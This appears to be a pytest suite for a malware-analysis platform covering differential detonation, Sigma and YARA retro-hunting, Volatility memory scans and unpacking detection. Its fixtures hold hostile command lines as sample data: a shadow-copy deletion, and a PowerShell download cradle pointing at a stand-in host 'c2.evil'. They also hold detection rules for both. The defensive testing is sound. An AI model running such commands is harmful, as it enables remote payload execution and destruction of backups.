"""Unit and integration tests for Slice 3: Specialized Workbenches & Deep Forensics.

Tests:
1. Differential Detonation Matrix API (POST /api/v1/analysis/differential)
2. Threat Vault Retro-Hunter API with Sigma & YARA rules (POST /api/v1/vault/retro_hunt & GET history)
3. Volatility 3 Memory Forensics Introspection (POST /api/v1/sessions/{id}/memory/dump, GET dumps, POST scan)
4. Temporal Memory Diffing Engine flagging UNPACKING_DETECTED on entropy surges (POST /api/v1/sessions/{id}/memory/diff)
"""

from __future__ import annotations

import json
import shutil
import tempfile
import time
from pathlib import Path
from typing import Any

import pytest
from fastapi.testclient import TestClient

from app.analysis.differential import DifferentialAnalyzer
from app.analysis.memory_diff import compare_memory_dumps
from app.analysis.retro_hunter import RetroHunter
from app.analysis.volatility_engine import VolatilityEngine
from app.core.config import settings
from app.db.vault import ThreatVault, VaultEntry
from app.hypervisor.memory_dump import generate_mock_memory_dump
from app.main import app


@pytest.fixture
def client() -> TestClient:
    return TestClient(app)


@pytest.fixture
def temp_vault_and_sessions(tmp_path: Path, monkeypatch):
    """Provides isolated vault DB and sessions directory."""
    db_file = tmp_path / "slice3_vault.db"
    vault = ThreatVault.get_instance(db_path=db_file)
    monkeypatch.setattr(ThreatVault, "get_instance", classmethod(lambda cls, *args, **kwargs: vault))

    orig_vault_path = settings.VAULT_DB_PATH
    orig_sessions_dir = settings.SESSIONS_DIR

    sessions_dir = tmp_path / "sessions"
    sessions_dir.mkdir(parents=True, exist_ok=True)

    object.__setattr__(settings, "VAULT_DB_PATH", db_file)
    object.__setattr__(settings, "SESSIONS_DIR", sessions_dir)

    yield vault, sessions_dir

    object.__setattr__(settings, "VAULT_DB_PATH", orig_vault_path)
    object.__setattr__(settings, "SESSIONS_DIR", orig_sessions_dir)
    ThreatVault.reset_instance()


def test_differential_analysis_api(client: TestClient, temp_vault_and_sessions):
    """Test POST /api/v1/analysis/differential generates comparative process/network/file diffs and evasion heuristics."""
    vault, _ = temp_vault_and_sessions

    # Seed Session A (US profile, full detonation)
    bundle_a = {
        "events": [
            {
                "seq": 1,
                "category": "process",
                "action": "execve",
                "actor": {"pid": 100, "exe": "stealer.exe", "cmdline": "stealer.exe"},
            },
            {
                "seq": 2,
                "category": "process",
                "action": "spawn",
                "actor": {"pid": 200, "exe": "powershell.exe", "cmdline": "powershell.exe -enc JAB3AGMAY..."},
            },
            {
                "seq": 3,
                "category": "process",
                "action": "spawn",
                "actor": {"pid": 300, "exe": "vssadmin.exe", "cmdline": "vssadmin.exe delete shadows /all /quiet"},
            },
        ],
        "network_sinks": [
            {"request": "c2-outbound.org:443", "type": "https", "bytes": 8420},
            {"request": "pool.supportxmr.com:3333", "type": "tcp", "bytes": 1024},
        ],
        "dropped_files": [
            {"path": "C:\\Windows\\Temp\\miner.exe", "sha256": "4b227777d4dd1fc61c6f884f48641d02b4d121d3fd328cb08b5531fcacdabf8a"},
        ],
        "profile_details": {"locale": "en-US", "privilege": "admin", "is_air_gapped": False},
    }
    vault.archive_entry(
        VaultEntry(
            session_id="sess_diff_env_a",
            created_at=time.time(),
            created_at_iso="2026-11-23T10:00:00Z",
            sample_name="sample_trojan.exe",
            sample_sha256="4b227777d4dd1fc61c6f884f48641d02b4d121d3fd328cb08b5531fcacdabf8a",
            os_profile="win10_x64",
            verdict_score=95,
            verdict_severity="MALICIOUS",
            full_bundle=bundle_a,
        )
    )

    # Seed Session B (Restricted CIS profile, early termination / evasion)
    bundle_b = {
        "events": [
            {
                "seq": 1,
                "category": "process",
                "action": "execve",
                "actor": {"pid": 100, "exe": "stealer.exe", "cmdline": "stealer.exe"},
            },
        ],
        "network_sinks": [],
        "dropped_files": [],
        "profile_details": {"locale": "ru-RU", "privilege": "standard", "is_air_gapped": False},
    }
    vault.archive_entry(
        VaultEntry(
            session_id="sess_diff_env_b",
            created_at=time.time(),
            created_at_iso="2026-11-23T10:05:00Z",
            sample_name="sample_trojan.exe",
            sample_sha256="4b227777d4dd1fc61c6f884f48641d02b4d121d3fd328cb08b5531fcacdabf8a",
            os_profile="win10_cis",
            verdict_score=15,
            verdict_severity="BENIGN",
            full_bundle=bundle_b,
        )
    )

    # Call differential API
    resp = client.post(
        "/api/v1/analysis/differential",
        json={"session_a_id": "sess_diff_env_a", "session_b_id": "sess_diff_env_b"},
    )
    assert resp.status_code == 200, resp.text
    data = resp.json()

    assert data["session_a_id"] == "sess_diff_env_a"
    assert data["session_b_id"] == "sess_diff_env_b"
    assert data["verdict_score_a"] == 95
    assert data["verdict_score_b"] == 15
    assert data["score_delta"] == 80  # 95 - 15

    # Check Process Diffs
    procs = data["process_diff"]
    assert len(procs) >= 2
    # powershell should be unique to A
    ps_proc = next((p for p in procs if "powershell" in p["name"].lower()), None)
    assert ps_proc is not None
    assert ps_proc["diff_status"] == "unique_a"

    # Check Network Diffs
    nets = data["network_diff"]
    assert len(nets) >= 1
    assert any(n["diff_status"] == "unique_a" for n in nets)

    # Check Evasion Heuristics
    evasion_alerts = data["evasion_alerts"]
    assert len(evasion_alerts) >= 1
    # Should flag anti-CIS or locale evasion
    titles = [alert["title"] for alert in evasion_alerts]
    assert any("Geofencing" in t or "Evasion" in t or "Anti-Analysis" in t for t in titles)


def test_retro_hunter_sigma_and_yara_api(client: TestClient, temp_vault_and_sessions):
    """Test POST /api/v1/vault/retro_hunt executes Sigma and YARA rules and logs past hunt history."""
    vault, _ = temp_vault_and_sessions

    # Seed 2 historical sessions
    bundle_target = {
        "events": [
            {
                "seq": 1,
                "category": "process",
                "action": "execve",
                "actor": {"pid": 500, "exe": "powershell.exe", "cmdline": "powershell.exe -NoP -enc DownloadString('http://c2.evil/pay.ps1')"},
            },
            {
                "seq": 2,
                "category": "process",
                "action": "spawn",
                "actor": {"pid": 501, "exe": "vssadmin.exe", "cmdline": "vssadmin.exe delete shadows"},
            },
        ],
        "network_sinks": [],
        "dropped_files": [{"path": "/tmp/mimikatz.bin", "sha256": "deadbeef"}],
        "profile_details": {},
    }
    vault.archive_entry(
        VaultEntry(
            session_id="sess_retro_target_01",
            created_at=time.time(),
            created_at_iso="2026-11-23T10:00:00Z",
            sample_name="downloader.ps1",
            sample_sha256="deadbeef12345678",
            os_profile="win10_x64",
            verdict_score=90,
            verdict_severity="MALICIOUS",
            full_bundle=bundle_target,
        )
    )

    bundle_clean = {
        "events": [
            {
                "seq": 1,
                "category": "process",
                "action": "execve",
                "actor": {"pid": 10, "exe": "/bin/echo", "cmdline": "echo hello"},
            }
        ],
        "network_sinks": [],
        "dropped_files": [],
        "profile_details": {},
    }
    vault.archive_entry(
        VaultEntry(
            session_id="sess_retro_clean_02",
            created_at=time.time(),
            created_at_iso="2026-11-23T10:05:00Z",
            sample_name="clean_tool.sh",
            sample_sha256="c1ea110022334455",
            os_profile="linux_alpine",
            verdict_score=0,
            verdict_severity="CLEAN",
            full_bundle=bundle_clean,
        )
    )

    # 1. Test Sigma Rule Hunting
    sigma_rule = """title: Suspicious PowerShell Download
id: test_sigma_ps
logsource:
    category: process_creation
detection:
    selection:
        Image|endswith: 'powershell.exe'
        CommandLine|contains: 'DownloadString'
    condition: selection
"""
    resp_sigma = client.post(
        "/api/v1/vault/retro_hunt",
        json={"rule_type": "sigma", "rule_content": sigma_rule, "max_sessions": 50},
    )
    assert resp_sigma.status_code == 200, resp_sigma.text
    data_sigma = resp_sigma.json()
    assert data_sigma["rule_type"] == "sigma"
    assert data_sigma["scanned_sessions_count"] >= 2
    assert data_sigma["matched_sessions_count"] >= 1
    assert data_sigma["execution_time_ms"] < 2000.0  # Sub-2.0s guarantee

    match = data_sigma["matches"][0]
    assert match["session_id"] == "sess_retro_target_01"
    assert len(match["matched_snippets"]) >= 1
    snippet = match["matched_snippets"][0]
    assert snippet["process_name"] == "powershell.exe"
    assert "DownloadString" in snippet["cmdline"]

    # 2. Test YARA Rule Hunting (against dropped files and process strings)
    yara_rule = """rule Suspicious_Shadow_Deleter {
    strings:
        $s1 = "delete shadows" ascii wide nocase
    condition:
        any of them
}"""
    resp_yara = client.post(
        "/api/v1/vault/retro_hunt",
        json={"rule_type": "yara", "rule_content": yara_rule, "max_sessions": 50},
    )
    assert resp_yara.status_code == 200, resp_yara.text
    data_yara = resp_yara.json()
    assert data_yara["rule_type"] == "yara"
    assert data_yara["matched_sessions_count"] >= 1

    # 3. Test Past Hunts History Endpoint
    resp_hist = client.get("/api/v1/vault/retro_hunt/history?limit=10")
    assert resp_hist.status_code == 200
    hist = resp_hist.json()
    assert hist["count"] >= 2
    assert any(h["rule_type"] == "sigma" for h in hist["history"])
    assert any(h["rule_type"] == "yara" for h in hist["history"])


def test_volatility_memory_dump_and_scan_api(client: TestClient, temp_vault_and_sessions):
    """Test memory dump capture and Volatility 3 introspection scan via REST API."""
    _, sessions_dir = temp_vault_and_sessions
    sess_id = "sess_volatility_test_01"
    s_dir = sessions_dir / sess_id
    s_dir.mkdir(parents=True, exist_ok=True)

    # 1. Trigger synthetic memory dump capture for offline Volatility fixture test
    resp_dump = client.post(
        f"/api/v1/sessions/{sess_id}/memory/dump",
        json={"synthetic": True},
    )
    assert resp_dump.status_code == 200, resp_dump.text
    dump_data = resp_dump.json()
    assert "dump_filename" in dump_data
    assert "dump_path" in dump_data
    assert Path(dump_data["dump_path"]).exists()

    # 2. List captured dumps
    resp_list = client.get(f"/api/v1/sessions/{sess_id}/memory/dumps")
    assert resp_list.status_code == 200
    dumps = resp_list.json()
    assert len(dumps) >= 1
    assert dumps[0]["filename"].endswith(".raw")

    # 3. Execute Volatility 3 scan
    dump_filename = dumps[0]["filename"]
    resp_scan = client.post(
        f"/api/v1/sessions/{sess_id}/memory/scan",
        json={"dump_filename": dump_filename},
    )
    assert resp_scan.status_code == 200, resp_scan.text
    scan_data = resp_scan.json()

    # Verify Hidden Processes (DKOM unlinked)
    assert "hidden_processes" in scan_data
    assert len(scan_data["hidden_processes"]) >= 1
    hidden = scan_data["hidden_processes"][0]
    assert "pid" in hidden
    assert "name" in hidden

    # Verify Malfind unbacked RWX regions
    assert "malfind_regions" in scan_data
    assert len(scan_data["malfind_regions"]) >= 1
    malfind = scan_data["malfind_regions"][0]
    assert malfind["protection"] == "PAGE_EXECUTE_READWRITE"
    assert malfind["entropy"] > 0.0
    assert len(malfind["disassembly"]) >= 1
    assert "hex_dump" in malfind
    # Verify standard 16 B/line format with ASCII representation
    assert "|" in malfind["hex_dump"]

    # Verify Netscan sockets and SSDT hooks
    assert "network_sockets" in scan_data
    assert "ssdt_hooks" in scan_data


def test_temporal_memory_diff_unpacking_api(client: TestClient, temp_vault_and_sessions):
    """Test POST /api/v1/sessions/{id}/memory/diff detects segment deltas and flags UNPACKING_DETECTED."""
    _, sessions_dir = temp_vault_and_sessions
    sess_id = "sess_diff_temporal_test_01"
    s_dir = sessions_dir / sess_id
    mem_dir = s_dir / "memory"
    mem_dir.mkdir(parents=True, exist_ok=True)

    dump_t1 = mem_dir / "dump_t1_base.raw"
    dump_t2 = mem_dir / "dump_t2_unpacked.raw"

    # T1: Baseline memory state (no injected RWX, normal entropy)
    generate_mock_memory_dump(dump_t1, inject_hidden_proc=False, inject_malfind=False, entropy_surge=False)

    # T2: Later keyframe (injected RWX payload with high Shannon entropy)
    generate_mock_memory_dump(dump_t2, inject_hidden_proc=True, inject_malfind=True, entropy_surge=True)

    resp = client.post(
        f"/api/v1/sessions/{sess_id}/memory/diff",
        json={"dump_t1": dump_t1.name, "dump_t2": dump_t2.name},
    )
    assert resp.status_code == 200, resp.text
    diff_data = resp.json()

    assert diff_data["session_id"] == sess_id
    assert diff_data["new_allocations_count"] >= 1
    assert "UNPACKING_DETECTED" in diff_data["verdict_impact"]
    assert len(diff_data["diff_items"]) >= 1

    # Verify diff item fields
    item = diff_data["diff_items"][0]
    assert "change_type" in item
    assert "address" in item
    assert "size_bytes" in item
    assert "entropy_delta" in item
